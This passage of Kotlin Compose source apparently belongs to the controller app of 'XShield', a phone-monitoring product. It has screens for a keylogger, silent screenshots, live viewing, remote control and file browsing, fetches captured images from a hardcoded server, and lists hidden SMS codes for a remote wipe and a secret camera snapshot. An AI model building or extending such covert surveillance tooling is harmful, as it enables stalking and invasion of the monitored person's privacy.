                                                XshieldRepository.selectedDevice.value = ""
                                            }
                                        }
                                    }
                                },
                                onRemoveDeviceTemporarily = { device ->
                                    XshieldRepository.disconnectDeviceTemporarily(device) {
                                        childDevices.remove(device)
                                        if (selectedDevice == device) {
                                            if (childDevices.isNotEmpty()) {
                                                XshieldRepository.selectDevice(childDevices.first())
                                            } else {
                                                XshieldRepository.selectedDevice.value = ""
                                            }
                                        }
                                    }
                                },
                                onNavigateTo = { screen -> currentScreen = screen },
                                onServerToggle = { enabled ->
                                    if (enabled) webServer?.start() else webServer?.stop()
                                },
                                onClearAllData = {
                                    XshieldRepository.clearAllDataFromFirebase {
                                        childDevices.clear()
                                        XshieldRepository.selectedDevice.value = ""
                                    }
                                }
                            )
                            "SMS" -> SmsMmsScreen(initialTabIsMms = false)
                            "MMS" -> SmsMmsScreen(initialTabIsMms = true)
                            "Calls" -> CallsScreen(initialViewIsBlockNumber = false)
                            "Locations" -> LocationsScreen()
                            "Pictures" -> PicturesScreen()
                            "Apps" -> AppsScreen()
                            "Calendar" -> SimplePlaceholderScreen("Calendar Agenda Logs", "Monitors targeted events and calendar scheduling on child device.") {
                                CalendarPlaceholder()
                            }
                            "Site Web" -> WebBrowserHistoryScreen()
                            "Screenshot" -> SimplePlaceholderScreen("Remote Screenshot Monitor", "Captures target screen viewport and displays chronological screenshot files.") {
                                ScreenshotPlaceholder()
                            }
                            "Instant messaging" -> InstantMessagesScreen()
                            "Remote control" -> RemoteControlScreen()
                            "Live viewing" -> LiveViewingScreen()
                            "File Explorer" -> FileExplorerScreen()
                            "Schedule restriction" -> ScheduleRestrictionScreen()
                            "SMS Commands" -> SimplePlaceholderScreen("RIZWIQ Remote Keycodes", "Allows triggering remote shell command updates via raw hidden remote text codes.") {
                                CommandsPlaceholder()
                            }
                            "Alerts" -> AlertsScreen()
                            "Device Health" -> DeviceHealthScreen()
                            "Keylogger" -> KeyloggerScreen()
                            "Statistics" -> StatisticsScreen()
                            "My account" -> SimplePlaceholderScreen("Account & Licensing", "Details for client subscription telemetry, active serial keys, and plan tier limits.") {
                                AccountPlaceholder()
                            }
                             else -> DashboardScreen(
                                selectedDevice = selectedDevice,
                                childDevices = childDevices,
                                onDeviceSelected = { device -> XshieldRepository.selectDevice(device) },
                                onAddDeviceClick = { showAddDeviceDialog = true },
                                onDeleteDevicePermanently = { device ->
                                    XshieldRepository.deleteDeviceFromFirebase(device) {
                                        childDevices.remove(device)
                                        if (selectedDevice == device) {
                                            if (childDevices.isNotEmpty()) {
                                                XshieldRepository.selectDevice(childDevices.first())
                                            } else {
                                                XshieldRepository.selectedDevice.value = ""
                                            }
                                        }
                                    }
                                },
                                onRemoveDeviceTemporarily = { device ->
                                    XshieldRepository.disconnectDeviceTemporarily(device) {
                                        childDevices.remove(device)
                                        if (selectedDevice == device) {
                                            if (childDevices.isNotEmpty()) {
                                                XshieldRepository.selectDevice(childDevices.first())
                                            } else {
                                                XshieldRepository.selectedDevice.value = ""
                                            }
                                        }
                                    }
                                },
                                onNavigateTo = { screen -> currentScreen = screen },
                                onServerToggle = { enabled ->
                                    if (enabled) webServer?.start() else webServer?.stop()
                                },
                                onClearAllData = {
                                    XshieldRepository.clearAllDataFromFirebase {
                                        childDevices.clear()
                                        XshieldRepository.selectedDevice.value = ""
                                    }
                                }
                            )
                        }
                    }
                }
            }
        }
    }

    if (showAddDeviceDialog) {
        AlertDialog(
            onDismissRequest = { 
                showAddDeviceDialog = false
                newDeviceName = ""
            },
            title = { Text("Link New Managed Device") },
            text = {
                Column(verticalArrangement = Arrangement.spacedBy(8.dp)) {
                    Text("Enter the 6-digit pairing code from the child app setup screen:")
                    OutlinedTextField(
                        value = newDeviceName,
                        onValueChange = { if (it.length <= 6 && it.all { c -> c.isDigit() }) newDeviceName = it },
                        placeholder = { Text("e.g. 123456") },
                        singleLine = true,
                        colors = OutlinedTextFieldDefaults.colors(
                            focusedBorderColor = AccentTeal,
                            unfocusedBorderColor = BorderColor
                        )
                    )
                }
            },
            confirmButton = {
                TextButton(
                    onClick = {
                        if (newDeviceName.length == 6) {
                            val rtdb = FirebaseConfigManager.getDefaultDb()
                            rtdb.getReference("pairing").child(newDeviceName).get()
                                .addOnSuccessListener { snapshot ->
                                    if (snapshot.exists()) {
                                        val devId = snapshot.child("deviceId").value?.toString()
                                        if (devId != null) {
                                            XshieldRepository.selectDevice(devId)
                                            Toast.makeText(context, "Device linked successfully!", Toast.LENGTH_SHORT).show()
                                        } else {
                                            Toast.makeText(context, "Invalid pairing code data.", Toast.LENGTH_LONG).show()
                                        }
                                    } else {
                                        Toast.makeText(context, "Invalid pairing code.", Toast.LENGTH_LONG).show()
                                    }
                                }
                                .addOnFailureListener {
                                    Toast.makeText(context, "Link failed: ${it.message}", Toast.LENGTH_LONG).show()
                                }
                            showAddDeviceDialog = false
                            newDeviceName = ""
                        }
                    }
                ) {
                    Text("LINK", color = AccentTeal, fontWeight = FontWeight.Bold)
                }
            },
            dismissButton = {
                TextButton(
                    onClick = {
                        showAddDeviceDialog = false
                        newDeviceName = ""
                    }
                ) {
                    Text("CANCEL", color = LightText)
                }
            }
        )
    }
}

// ==========================================
// MOCK PLACEHOLDER SCREENS & COMPOSABLES
// ==========================================
@Composable
fun SimplePlaceholderScreen(
    title: String,
    desc: String,
    content: @Composable () -> Unit
) {
    Column(
        modifier = Modifier
            .fillMaxSize()
            .background(BackgroundGrey)
            .padding(16.dp),
        verticalArrangement = Arrangement.spacedBy(16.dp)
    ) {
        Card(
            modifier = Modifier.fillMaxWidth(),
            colors = CardDefaults.cardColors(containerColor = WhiteSurface),
            shape = RoundedCornerShape(12.dp),
            elevation = CardDefaults.cardElevation(defaultElevation = 2.dp)
        ) {
            Column(modifier = Modifier.padding(16.dp)) {
                Text(text = title, fontWeight = FontWeight.Bold, color = DarkText, fontSize = 16.sp)
                Spacer(modifier = Modifier.height(4.dp))
                Text(text = desc, color = LightText, fontSize = 12.sp)
            }
        }

        Card(
            modifier = Modifier
                .fillMaxWidth()
                .weight(1f),
            colors = CardDefaults.cardColors(containerColor = WhiteSurface),
            shape = RoundedCornerShape(12.dp)
        ) {
            Box(
                modifier = Modifier.fillMaxSize().padding(16.dp),
                contentAlignment = Alignment.TopStart
            ) {
                content()
            }
        }
    }
}

@Composable
fun CalendarPlaceholder() {
    val events = listOf(
        Pair("Science Project Submission", "Today 14:00 • School"),
        Pair("Dentist Appointment", "Tomorrow 16:30 • Care Dental"),
        Pair("Math Quiz Homework", "2026-06-08 09:00 • Classroom 4")
    )
    Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
        events.forEach { ev ->
            Row(horizontalArrangement = Arrangement.spacedBy(12.dp)) {
                Icon(Icons.Default.EventNote, contentDescription = null, tint = AccentTeal)
                Column {
                    Text(text = ev.first, fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text(text = ev.second, fontSize = 12.sp, color = LightText)
                }
            }
            Divider(color = BorderColor)
        }
    }
}

// WebBrowserHistoryScreen handles browsing logs dynamically from Firebase

@OptIn(ExperimentalMaterial3Api::class)
@Composable
fun ScreenshotPlaceholder() {
    val context = androidx.compose.ui.platform.LocalContext.current
    val screenshotsList = XshieldRepository.screenshotsList
    val commandResults = XshieldRepository.commandResults
    val screenshotStatus = commandResults["screenshot"] ?: ""

    var selectedShot by remember { mutableStateOf<XshieldRepository.ScreenshotRecord?>(null) }
    var isCapturing by remember { mutableStateOf(false) }
    val coroutineScope = rememberCoroutineScope()

    // Reset "capturing" spinner when status changes
    LaunchedEffect(screenshotStatus) {
        if (screenshotStatus.isNotEmpty()) isCapturing = false
    }

    if (selectedShot != null) {
        val shot = selectedShot!!
        // ── Inline Detailed Viewer ──────────────────────────────────────────
        Column(
            modifier = Modifier
                .fillMaxSize()
                .background(Color(0xFF0F172A), RoundedCornerShape(16.dp))
                .border(1.dp, BorderColor.copy(alpha = 0.2f), RoundedCornerShape(16.dp))
                .padding(12.dp)
        ) {
            // Header Row
            Row(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(bottom = 12.dp),
                verticalAlignment = Alignment.CenterVertically,
                horizontalArrangement = Arrangement.SpaceBetween
            ) {
                // Back Button
                IconButton(
                    onClick = { selectedShot = null },
                    modifier = Modifier
                        .background(Color.White.copy(alpha = 0.1f), CircleShape)
                        .size(36.dp)
                ) {
                    Icon(
                        imageVector = Icons.Default.ArrowBack,
                        contentDescription = "Back",
                        tint = Color.White,
                        modifier = Modifier.size(20.dp)
                    )
                }

                // Info Title (Timestamp)
                Column(
                    modifier = Modifier
                        .weight(1f)
                        .padding(horizontal = 12.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Text(
                        text = shot.name.ifBlank { "Screenshot" },
                        color = Color.White,
                        fontSize = 14.sp,
                        fontWeight = FontWeight.Bold,
                        maxLines = 1,
                        overflow = TextOverflow.Ellipsis
                    )
                    val displayTime = remember(shot.capturedAt) {
                        if (shot.capturedAt > 0) {
                            java.text.SimpleDateFormat("dd MMM yyyy, HH:mm:ss", java.util.Locale.getDefault())
                                .format(java.util.Date(shot.capturedAt))
                        } else ""
                    }
                    if (displayTime.isNotEmpty()) {
                        Text(
                            text = displayTime,
                            color = Color.White.copy(alpha = 0.6f),
                            fontSize = 11.sp
                        )
                    }
                }

            }
            // (Download moved to bottom action bar)

            // Image view area
            Box(
                modifier = Modifier
                    .fillMaxWidth()
                    .weight(1f)
                    .clip(RoundedCornerShape(8.dp))
                    .background(Color.Black),
                contentAlignment = Alignment.Center
            ) {
                if (shot.base64Data != null) {
                    // Decode and display base64 image
                    val bitmap = remember(shot.base64Data) {
                        try {
                            val bytes = android.util.Base64.decode(shot.base64Data, android.util.Base64.DEFAULT)
                            android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                        } catch (e: Exception) { null }
                    }
                    if (bitmap != null) {
                        androidx.compose.foundation.Image(
                            bitmap = bitmap.asImageBitmap(),
                            contentDescription = shot.name,
                            modifier = Modifier.fillMaxSize(),
                            contentScale = androidx.compose.ui.layout.ContentScale.Fit
                        )
                    } else {
                        Text("Could not decode image", color = Color.White)
                    }
                } else if (shot.hostingerFileId != null) {
                    // Load from Hostinger URL
                    // Use the same proven download.php endpoint the File Explorer/preview uses,
                    // so the screenshot image actually loads (the /files/{id}/view path was unreliable).
                    val imageUrl = "https://skillsupriselab.com/kss/download.php?file_id=${shot.hostingerFileId}&version=original"
                    val token = XshieldRepository.getHostingerTokenForSelectedDevice()
                    val imageBitmap = remember(shot.hostingerFileId) {
                        androidx.compose.runtime.mutableStateOf<android.graphics.Bitmap?>(null)
                    }
                    LaunchedEffect(shot.hostingerFileId) {
                        kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
                            try {
                                val conn = java.net.URL(imageUrl).openConnection() as java.net.HttpURLConnection
                                conn.setRequestProperty("Authorization", "Bearer $token")
                                conn.connect()
                                val bmp = android.graphics.BitmapFactory.decodeStream(conn.inputStream)
                                conn.disconnect()
                                imageBitmap.value = bmp
                            } catch (e: Exception) { e.printStackTrace() }
                        }
                    }
                    val bmp = imageBitmap.value
                    if (bmp != null) {
                        androidx.compose.foundation.Image(
                            bitmap = bmp.asImageBitmap(),
                            contentDescription = shot.name,
                            modifier = Modifier.fillMaxSize(),
                            contentScale = androidx.compose.ui.layout.ContentScale.Fit
                        )
                    } else {
                        CircularProgressIndicator(color = AccentTeal)
                    }
                } else {
                    Column(horizontalAlignment = Alignment.CenterHorizontally) {
                        Icon(
                            imageVector = Icons.Default.BrokenImage,
                            contentDescription = null,
                            tint = Color.Gray,
                            modifier = Modifier.size(64.dp)
                        )
                        Spacer(Modifier.height(8.dp))
                        Text("Image not available", color = Color.Gray)
                    }
                }
            }

            // ── Bottom action bar: Download | Clear | Clear DB ──────────────────
            Spacer(modifier = Modifier.height(12.dp))
            var isDeleting by remember { mutableStateOf(false) }
            Row(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(top = 4.dp),
                horizontalArrangement = Arrangement.spacedBy(8.dp)
            ) {
                // Download button
                Button(
                    onClick = {
                        coroutineScope.launch {
                            if (shot.hostingerFileId != null) {
                                XshieldRepository.downloadFileFromHostinger(
                                    context = context,
                                    fileId = shot.hostingerFileId,
                                    fileName = shot.name,
                                    mimeType = "image/jpeg",
                                    onComplete = { success ->
                                        Toast.makeText(context, if (success) "Saved to Downloads!" else "Download failed", Toast.LENGTH_SHORT).show()
                                    }
                                )
                            } else if (shot.base64Data != null) {
                                try {
                                    val bytes = android.util.Base64.decode(shot.base64Data, android.util.Base64.DEFAULT)
                                    val values = android.content.ContentValues().apply {
                                        put(android.provider.MediaStore.Images.Media.DISPLAY_NAME, shot.name)
                                        put(android.provider.MediaStore.Images.Media.MIME_TYPE, "image/jpeg")
                                        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.Q) {
                                            put(android.provider.MediaStore.Images.Media.RELATIVE_PATH, android.os.Environment.DIRECTORY_PICTURES + "/XShield")
                                        }
                                    }
                                    val uri = context.contentResolver.insert(android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI, values)
                                    uri?.let {
                                        context.contentResolver.openOutputStream(it)?.use { os -> os.write(bytes) }
                                        Toast.makeText(context, "Screenshot saved to Gallery!", Toast.LENGTH_SHORT).show()
                                    }
                                } catch (e: Exception) {
                                    Toast.makeText(context, "Save failed: ${e.message}", Toast.LENGTH_SHORT).show()
                                }
                            } else {
                                Toast.makeText(context, "No data available", Toast.LENGTH_SHORT).show()
                            }
                        }
                    },
                    modifier = Modifier.weight(1f),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF1565C0)),
                    shape = RoundedCornerShape(8.dp),
                    contentPadding = PaddingValues(vertical = 10.dp)
                ) {
                    Icon(Icons.Default.Download, null, tint = Color.White, modifier = Modifier.size(16.dp))
                    Spacer(Modifier.width(4.dp))
                    Text("Download", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                }

                // Clear (Firebase only)
                Button(
                    onClick = {
                        if (!isDeleting) {
                            isDeleting = true
                            XshieldRepository.deleteScreenshot(
                                id = shot.id,
                                fileId = shot.hostingerFileId,
                                deleteFromHostinger = false
                            ) { success ->
                                isDeleting = false
                                Toast.makeText(context, if (success) "Cleared from list" else "Delete failed", Toast.LENGTH_SHORT).show()
                                if (success) selectedShot = null
                            }
                        }
                    },
                    modifier = Modifier.weight(1f),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF6A1B9A)),
                    shape = RoundedCornerShape(8.dp),
                    contentPadding = PaddingValues(vertical = 10.dp),
                    enabled = !isDeleting
                ) {
                    if (isDeleting) {
                        CircularProgressIndicator(modifier = Modifier.size(14.dp), color = Color.White, strokeWidth = 2.dp)
                    } else {
                        Icon(Icons.Default.Clear, null, tint = Color.White, modifier = Modifier.size(16.dp))
                        Spacer(Modifier.width(4.dp))
                        Text("Clear", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                    }
                }

                // Clear DB (Firebase + Hostinger server)
                Button(
                    onClick = {
                        if (!isDeleting) {
                            isDeleting = true
                            XshieldRepository.deleteScreenshot(
                                id = shot.id,
                                fileId = shot.hostingerFileId,
                                deleteFromHostinger = true
                            ) { success ->
                                isDeleting = false
                                Toast.makeText(context, if (success) "Deleted from server & list" else "Server delete failed", Toast.LENGTH_SHORT).show()
                                if (success) selectedShot = null
                            }
                        }
                    },
                    modifier = Modifier.weight(1f),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFFB71C1C)),
                    shape = RoundedCornerShape(8.dp),
                    contentPadding = PaddingValues(vertical = 10.dp),
                    enabled = !isDeleting
                ) {
                    if (isDeleting) {
                        CircularProgressIndicator(modifier = Modifier.size(14.dp), color = Color.White, strokeWidth = 2.dp)
                    } else {
                        Icon(Icons.Default.DeleteForever, null, tint = Color.White, modifier = Modifier.size(16.dp))
                        Spacer(Modifier.width(4.dp))
                        Text("Delete", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                    }
                }
            }
        }
    } else {
        // ── Main Grid Screen ────────────────────────────────────────────────────────
        Column(
            modifier = Modifier
                .fillMaxSize()
                .verticalScroll(rememberScrollState()),
            verticalArrangement = Arrangement.spacedBy(16.dp)
        ) {
            // Capture button
            Button(
                onClick = {
                    isCapturing = true
                    XshieldRepository.triggerScreenshot()
                },
                colors = ButtonDefaults.buttonColors(
                    containerColor = Color(0xFF1565C0)
                ),
                shape = RoundedCornerShape(8.dp),
                modifier = Modifier.fillMaxWidth(),
                enabled = !isCapturing
            ) {
                if (isCapturing) {
                    CircularProgressIndicator(
                        modifier = Modifier.size(18.dp),
                        color = Color.White,
                        strokeWidth = 2.dp
                    )
                    Spacer(modifier = Modifier.width(10.dp))
                    Text("CAPTURING...", fontWeight = FontWeight.Bold, color = Color.White)
                } else {
                    Icon(Icons.Default.Screenshot, contentDescription = null, tint = Color.White)
                    Spacer(modifier = Modifier.width(8.dp))
                    Text("CAPTURE SILENT SCREENSHOT", fontWeight = FontWeight.Bold, color = Color.White)
                }
            }

            // Status chip
            if (screenshotStatus.isNotEmpty()) {
                Surface(
                    shape = RoundedCornerShape(20.dp),
                    color = when {
                        screenshotStatus.contains("success", ignoreCase = true) -> Color(0xFF1B5E20)
                        screenshotStatus.contains("error", ignoreCase = true) -> Color(0xFF7F0000)
                        screenshotStatus.contains("upload", ignoreCase = true) -> Color(0xFF0D47A1)
                        else -> Color(0xFF1A1A2E)
                    },
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Row(
                        modifier = Modifier.padding(horizontal = 12.dp, vertical = 8.dp),
                        verticalAlignment = Alignment.CenterVertically,
                        horizontalArrangement = Arrangement.spacedBy(8.dp)
                    ) {
                        Icon(
                            imageVector = when {
                                screenshotStatus.contains("success", ignoreCase = true) -> Icons.Default.CheckCircle
                                screenshotStatus.contains("error", ignoreCase = true) -> Icons.Default.Error
                                else -> Icons.Default.Info
                            },
                            contentDescription = null,
                            tint = Color.White,
                            modifier = Modifier.size(16.dp)
                        )
                        Text(
                            text = screenshotStatus,
                            color = Color.White,
                            fontSize = 12.sp,
                            modifier = Modifier.weight(1f)
                        )
                    }
                }
            }

            Divider(color = BorderColor)

            // Screenshots grid
            if (screenshotsList.isEmpty()) {
                Box(
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(vertical = 32.dp),
                    contentAlignment = Alignment.Center
                ) {
                    Column(horizontalAlignment = Alignment.CenterHorizontally) {
                        Icon(
                            imageVector = Icons.Default.Screenshot,
                            contentDescription = null,
                            tint = LightText,
                            modifier = Modifier.size(48.dp)
                        )
                        Spacer(modifier = Modifier.height(8.dp))
                        Text(
                            "No screenshots yet",
                            color = LightText,
                            fontSize = 14.sp,
                            textAlign = TextAlign.Center
                        )
                        Text(
                            "Tap 'Capture' above to take a silent screenshot",
                            color = LightText,
                            fontSize = 12.sp,
                            textAlign = TextAlign.Center
                        )
                    }
                }
            } else {
                Text(
                    "Captured Screenshots (${screenshotsList.size})",
                    fontWeight = FontWeight.Bold,
                    color = DarkText,
                    fontSize = 14.sp
                )

                // Wrap in a horizontal scroll if many items, or use a lazy grid
                val chunkSize = 3
                screenshotsList.chunked(chunkSize).forEach { rowShots ->
                    Row(
                        horizontalArrangement = Arrangement.spacedBy(10.dp),
                        modifier = Modifier.fillMaxWidth()
                    ) {
                        rowShots.forEach { shot ->
                            ShotThumbnail(
                                shot = shot,
                                modifier = Modifier.weight(1f),
                                onClick = { selectedShot = shot }
                            )
                        }
                        // Fill remaining cells to keep alignment
                        repeat(chunkSize - rowShots.size) {
                            Spacer(modifier = Modifier.weight(1f))
                        }
                    }
                }
            }
        }
    }
}

@Composable
private fun ShotThumbnail(
    shot: XshieldRepository.ScreenshotRecord,
    modifier: androidx.compose.ui.Modifier,
    onClick: () -> Unit
) {
    val context = androidx.compose.ui.platform.LocalContext.current
    val timeStr = remember(shot.capturedAt) {
        if (shot.capturedAt > 0) {
            java.text.SimpleDateFormat("HH:mm:ss\ndd MMM", java.util.Locale.getDefault())
                .format(java.util.Date(shot.capturedAt))
        } else shot.name.take(12)
    }

    Card(
        modifier = modifier
            .aspectRatio(0.65f)
            .clickable { onClick() }
            .border(1.dp, BorderColor, RoundedCornerShape(8.dp)),
        shape = RoundedCornerShape(8.dp),
        colors = CardDefaults.cardColors(containerColor = Color(0xFF1A1A2E))
    ) {
        Box(modifier = androidx.compose.ui.Modifier.fillMaxSize()) {
            // Thumbnail image
            if (shot.base64Data != null) {
                val bmp = remember(shot.base64Data) {
                    try {
                        val bytes = android.util.Base64.decode(shot.base64Data, android.util.Base64.DEFAULT)
                        android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                    } catch (e: Exception) { null }
                }
                if (bmp != null) {
                    androidx.compose.foundation.Image(
                        bitmap = bmp.asImageBitmap(),
                        contentDescription = null,
                        modifier = androidx.compose.ui.Modifier.fillMaxSize(),
                        contentScale = androidx.compose.ui.layout.ContentScale.Crop
                    )
                }
            } else if (shot.hostingerFileId != null) {
                val token = XshieldRepository.getHostingerTokenForSelectedDevice()
                HostingerImagePreview(
                    fileId = shot.hostingerFileId,
                    token = token,
                    modifier = androidx.compose.ui.Modifier.fillMaxSize()
                )
            } else {
                // Placeholder gradient for other cases
                Box(
                    modifier = androidx.compose.ui.Modifier
                        .fillMaxSize()
                        .background(
                            brush = androidx.compose.ui.graphics.Brush.verticalGradient(
                                colors = listOf(Color(0xFF1C2751), Color(0xFF0D1B3E))
                            )
                        ),
                    contentAlignment = Alignment.Center
                ) {
                    Icon(
                        Icons.Default.Screenshot,
                        contentDescription = null,
                        tint = Color(0xFF00D4FF),
                        modifier = androidx.compose.ui.Modifier.size(32.dp)
                    )
                }
            }

            // Dark overlay with timestamp at bottom
            Box(
                modifier = androidx.compose.ui.Modifier
                    .align(Alignment.BottomCenter)
                    .fillMaxWidth()
                    .background(Color(0xCC000000))
                    .padding(4.dp)
            ) {
                Text(
                    text = timeStr,
                    color = Color.White,
                    fontSize = 9.sp,
                    textAlign = TextAlign.Center,
                    modifier = androidx.compose.ui.Modifier.fillMaxWidth(),
                    lineHeight = 12.sp
                )
            }

            // Tap hint overlay
            Box(
                modifier = androidx.compose.ui.Modifier
                    .align(Alignment.TopEnd)
                    .padding(4.dp)
                    .background(Color(0x99000000), RoundedCornerShape(4.dp))
                    .padding(horizontal = 4.dp, vertical = 2.dp)
            ) {
                Icon(
                    Icons.Default.ZoomIn,
                    contentDescription = "View",
                    tint = Color.White,
                    modifier = androidx.compose.ui.Modifier.size(12.dp)
                )
            }

            // Download button (saves the screenshot to the parent phone's gallery)
            IconButton(
                onClick = { downloadScreenshot(context, shot) },
                modifier = androidx.compose.ui.Modifier
                    .align(Alignment.TopStart)
                    .padding(4.dp)
                    .size(28.dp)
                    .background(Color(0x99000000), RoundedCornerShape(4.dp))
            ) {
                Icon(
                    Icons.Default.Download,
                    contentDescription = "Download",
                    tint = Color.White,
                    modifier = androidx.compose.ui.Modifier.size(15.dp)
                )
            }
        }
    }
}

/** Saves a screenshot to the parent phone — from Hostinger if uploaded, else its base64 data. */
private fun downloadScreenshot(context: android.content.Context, shot: XshieldRepository.ScreenshotRecord) {
    val fid = shot.hostingerFileId
    val b64 = shot.base64Data
    when {
        fid != null -> XshieldRepository.downloadFileFromHostinger(
            context = context, fileId = fid, fileName = shot.name, mimeType = "image/jpeg",
            onComplete = { ok ->
                Toast.makeText(context, if (ok) "Saved to gallery" else "Download failed", Toast.LENGTH_SHORT).show()
            }
        )
        b64 != null -> {
            try {
                val bytes = android.util.Base64.decode(b64, android.util.Base64.DEFAULT)
                val values = android.content.ContentValues().apply {
                    put(android.provider.MediaStore.Images.Media.DISPLAY_NAME, shot.name)
                    put(android.provider.MediaStore.Images.Media.MIME_TYPE, "image/jpeg")
                    if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.Q) {
                        put(android.provider.MediaStore.Images.Media.RELATIVE_PATH, android.os.Environment.DIRECTORY_PICTURES + "/XShield")
                    }
                }
                val uri = context.contentResolver.insert(android.provider.MediaStore.Images.Media.EXTERNAL_CONTENT_URI, values)
                uri?.let { context.contentResolver.openOutputStream(it)?.use { os -> os.write(bytes) } }
                Toast.makeText(context, "Saved to gallery", Toast.LENGTH_SHORT).show()
            } catch (e: Exception) {
                Toast.makeText(context, "Save failed: ${e.message}", Toast.LENGTH_SHORT).show()
            }
        }
        else -> Toast.makeText(context, "No image data for this screenshot", Toast.LENGTH_SHORT).show()
    }
}


@Composable
fun ChatPlaceholder() {
    val chatNotifications = listOf(
        Pair("WhatsApp from David", "Hey! Did you complete the project? • Today 09:12"),
        Pair("Instagram notification", "jack_run shared a post • Today 08:30"),
        Pair("Discord chat #general", "Gaming session starts in 1 hour • Yesterday 22:15")
    )
    Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
        chatNotifications.forEach { chat ->
            Row(horizontalArrangement = Arrangement.spacedBy(12.dp)) {
                Icon(Icons.Default.Forum, contentDescription = null, tint = PlayWaveColor)
                Column {
                    Text(text = chat.first, fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text(text = chat.second, fontSize = 12.sp, color = LightText)
                }
            }
            Divider(color = BorderColor)
        }
    }
}

@Composable
fun FileExplorerPlaceholder() {
    val folders = listOf("/Pictures", "/Download", "/Documents", "/Android")
    Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
        Text("Target Root Directory: /storage/emulated/0/", fontWeight = FontWeight.Bold, color = LightText, fontSize = 12.sp)
        folders.forEach { folder ->
            Row(horizontalArrangement = Arrangement.spacedBy(12.dp), verticalAlignment = Alignment.CenterVertically) {
                Icon(Icons.Default.Folder, contentDescription = null, tint = Color(0xFFF0AD4E))
                Text(text = folder, fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
            }
            Divider(color = BorderColor)
        }
    }
}

@Composable
fun CommandsPlaceholder() {
    val commands = listOf(
        Pair("*123#STATUS", "Requests target battery, system health stats via SMS"),
        Pair("*123#WIPE", "Factory resets child device storage partition remotely"),
        Pair("*123#CAPTURE", "Triggers secret camera snapshot")
    )
    Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
        commands.forEach { cmd ->
            Row(horizontalArrangement = Arrangement.spacedBy(12.dp)) {
                Icon(Icons.Default.Code, contentDescription = null, tint = RedAlert)
                Column {
                    Text(text = cmd.first, fontWeight = FontWeight.Bold, fontSize = 14.sp, color = DarkText)
                    Text(text = cmd.second, fontSize = 12.sp, color = LightText)
                }
            }
            Divider(color = BorderColor)
        }
    }
}

@Composable
fun AccountPlaceholder() {
    Column(verticalArrangement = Arrangement.spacedBy(12.dp)) {
        DetailItemRow("Client Email", "parent_hub_unlimited@xshield.com")
        DetailItemRow("Active Devices", "Unlimited Devices Connected")
        DetailItemRow("License Status", "Community Edition (Permanently Free)")
        DetailItemRow("Active Tracker Since", "2026-05-15")
        DetailItemRow("Expiry Date", "Lifetime Coverage")
        
        Spacer(modifier = Modifier.height(16.dp))
        Box(
            modifier = Modifier
                .fillMaxWidth()
                .background(Color(0xFF5CB85C).copy(alpha = 0.15f), RoundedCornerShape(6.dp))
                .border(1.dp, Color(0xFF5CB85C), RoundedCornerShape(6.dp))
                .padding(12.dp),
            contentAlignment = Alignment.Center
        ) {
            Text(
                text = "ACTIVE COMMUNITY LICENSE • FULLY UNLOCKED",
                color = Color(0xFF2E7D32),
                fontSize = 12.sp,
                fontWeight = FontWeight.Bold
            )
        }
    }
}

@Composable
fun StartupErrorScreen(error: Throwable) {
    var showDetails by remember { mutableStateOf(false) }
    Column(
        modifier = Modifier
            .fillMaxSize()
            .background(Color(0xFF1A1D26))
            .padding(24.dp),
        horizontalAlignment = Alignment.CenterHorizontally,
        verticalArrangement = Arrangement.Center
    ) {
        Icon(
            imageVector = Icons.Default.Error,
            contentDescription = "Error",
            tint = Color(0xFFC62828),
            modifier = Modifier.size(64.dp)
        )
        Spacer(modifier = Modifier.height(16.dp))
        Text(
            text = "Startup Initialization Failed",
            color = Color.White,
            fontSize = 20.sp,
            fontWeight = FontWeight.Bold
        )
        Spacer(modifier = Modifier.height(8.dp))
        Text(
            text = "XShield encountered a critical error during startup. Details are shown below:",
            color = Color(0xFFA0A5B0),
            fontSize = 13.sp,
            textAlign = TextAlign.Center
        )
        Spacer(modifier = Modifier.height(16.dp))
        Card(
            modifier = Modifier
                .fillMaxWidth()
                .weight(1f, fill = false)
                .heightIn(max = 300.dp),
            colors = CardDefaults.cardColors(containerColor = Color(0xFF212833)),
            border = BorderStroke(1.dp, Color(0xFF2C3240))
        ) {
            Column(
                modifier = Modifier
                    .padding(16.dp)
                    .verticalScroll(rememberScrollState())
            ) {
                Text(
                    text = error.toString(),
                    color = Color(0xFFE57373),
                    fontSize = 12.sp,
                    fontFamily = androidx.compose.ui.text.font.FontFamily.Monospace
                )
                if (showDetails) {
                    Spacer(modifier = Modifier.height(8.dp))
                    Divider(color = Color(0xFF2C3240))
                    Spacer(modifier = Modifier.height(8.dp))
                    Text(
                        text = error.stackTraceToString(),
                        color = Color(0xFFE3E7ED),
                        fontSize = 10.sp,
                        fontFamily = androidx.compose.ui.text.font.FontFamily.Monospace
                    )
                }
            }
        }
        Spacer(modifier = Modifier.height(16.dp))
        Button(
            onClick = { showDetails = !showDetails },
            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00A8B5))
        ) {
            Text(if (showDetails) "HIDE STACKTRACE" else "SHOW STACKTRACE", color = Color(0xFF1E252D))
        }
    }
}
